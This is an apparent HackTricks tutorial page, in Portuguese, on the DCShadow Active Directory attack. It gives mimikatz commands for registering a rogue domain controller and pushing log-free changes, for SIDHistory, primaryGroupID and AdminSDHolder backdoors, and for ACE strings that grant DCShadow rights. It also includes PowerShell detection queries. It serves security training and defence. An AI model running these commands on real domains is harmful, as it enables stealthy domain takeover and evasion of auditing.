# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Informações básicas

Ele registra um **novo Controlador de Domínio** no AD e o usa para **enviar atributos** (SIDHistory, SPNs...) a objetos especificados **sem** deixar **logs** sobre as **modificações**. Você **precisa de privilégios de DA** e deve estar dentro do **domínio raiz**.\
Observe que, se você usar dados incorretos, aparecerão logs bem feios.<sup>[[2]](#references)</sup>

Para executar o ataque, você precisa de 2 instâncias do mimikatz. Uma delas iniciará os servidores RPC com privilégios de SYSTEM (é aqui que você deve indicar as alterações que deseja realizar), e a outra instância será usada para enviar os valores:

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

Observe que **`elevate::token`** não funcionará na sessão `mimikatz1`, pois isso elevaria os privilégios da thread, mas precisamos elevar o **privilégio do processo**.\
Você também pode selecionar um objeto "LDAP": `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

Você pode enviar as alterações usando uma conta DA ou uma conta de usuário com estas permissões mínimas:

- No **objeto de domínio**:
  - _DS-Install-Replica_ (Adicionar/Remover réplica no domínio)
  - _DS-Replication-Manage-Topology_ (Gerenciar a topologia de replicação)
  - _DS-Replication-Synchronize_ (Sincronização de replicação)
- O **objeto Sites** (e seus objetos filhos) no **contêiner Configuration**:
  - _CreateChild e DeleteChild_
- O objeto do **computador registrado como DC**:
  - _WriteProperty_ (não Write)
- O **objeto de destino**:
  - _WriteProperty_ (não Write)

Você pode usar [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1) para conceder esses privilégios a um usuário sem privilégios (observe que isso deixará alguns logs). Isso é muito mais restritivo do que ter privilégios de DA.\
Por exemplo: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` Isso significa que o nome de usuário _**student1**_ , ao fazer logon na máquina _**mcorp-student1**_ , tem permissões do DCShadow sobre o objeto _**root1user**_.

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>Usando o DCShadow para criar portas dos fundos

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>Abuso do grupo primário, lacunas de enumeração e detecção

- `primaryGroupID` é um atributo separado da lista de grupos `member`. DCShadow/DSInternals pode gravá-lo diretamente (por exemplo, definir `primaryGroupID=512` para **Domain Admins**) sem a aplicação de políticas pelo LSASS na máquina, mas o AD ainda **move** o usuário: alterar o PGID sempre remove a associação ao grupo primário anterior (o mesmo comportamento ocorre com qualquer grupo de destino), portanto, não é possível manter a associação ao grupo primário antigo.<sup>[[1]](#references)</sup>
- As ferramentas padrão impedem remover um usuário do grupo primário atual (`ADUC`, `Remove-ADGroupMember`), portanto, alterar o PGID normalmente exige gravações diretas no diretório (DCShadow/`Set-ADDBPrimaryGroup`).
- Os relatórios de associação são inconsistentes:
  - **Incluem** membros derivados do grupo primário: `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Centro de Administração.
  - **Omitiem** membros derivados do grupo primário: `Get-ADGroup "Domain Admins" -Properties member`, ADSI Edit ao inspecionar `member`, `Get-ADUser <user> -Properties memberOf`.
- As verificações recursivas podem não detectar membros do grupo primário se o **próprio grupo primário estiver aninhado** (por exemplo, o PGID do usuário aponta para um grupo aninhado dentro de Domain Admins); `Get-ADGroupMember -Recursive` ou filtros recursivos LDAP não retornarão esse usuário, a menos que a recursão resolva explicitamente os grupos primários.
- Truques com DACL: os invasores podem **negar ReadProperty** em `primaryGroupID` no usuário (ou no atributo `member` do grupo, para grupos não protegidos pelo AdminSDHolder), ocultando a associação efetiva da maioria das consultas do PowerShell; `net group` ainda resolverá a associação. Grupos protegidos pelo AdminSDHolder terão essas negações redefinidas.

Exemplos de detecção/monitoramento:

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

Verifique grupos privilegiados comparando a saída de `Get-ADGroupMember` com `Get-ADGroup -Properties member` ou o ADSI Edit para detectar discrepâncias causadas por `primaryGroupID` ou atributos ocultos.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception - Conceder permissões do DCShadow usando o DCShadow (sem registros de permissões modificadas)

Precisamos acrescentar as seguintes ACEs com o SID do nosso usuário no final:<sup>[[2]](#references)</sup>

- No objeto de domínio:
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- No objeto do computador do invasor: `(A;;WP;;;UserSID)`
- No objeto do usuário-alvo: `(A;;WP;;;UserSID)`
- No objeto Sites no contêiner Configuration: `(A;CI;CCDC;;;UserSID)`

Para obter a ACE atual de um objeto: `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

Neste caso, é necessário fazer **várias alterações**, não apenas uma. Na **sessão mimikatz1** (servidor RPC), use o parâmetro **`/stack` com cada alteração**. Em seguida, você precisa usar **`/push`** apenas uma vez para aplicar todas as alterações empilhadas do servidor malicioso.

[**Mais informações sobre o DCShadow no ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [TrustedSec - Aventuras com o comportamento, os relatórios e a exploração do grupo primário](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [Artigo sobre o DCShadow no ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
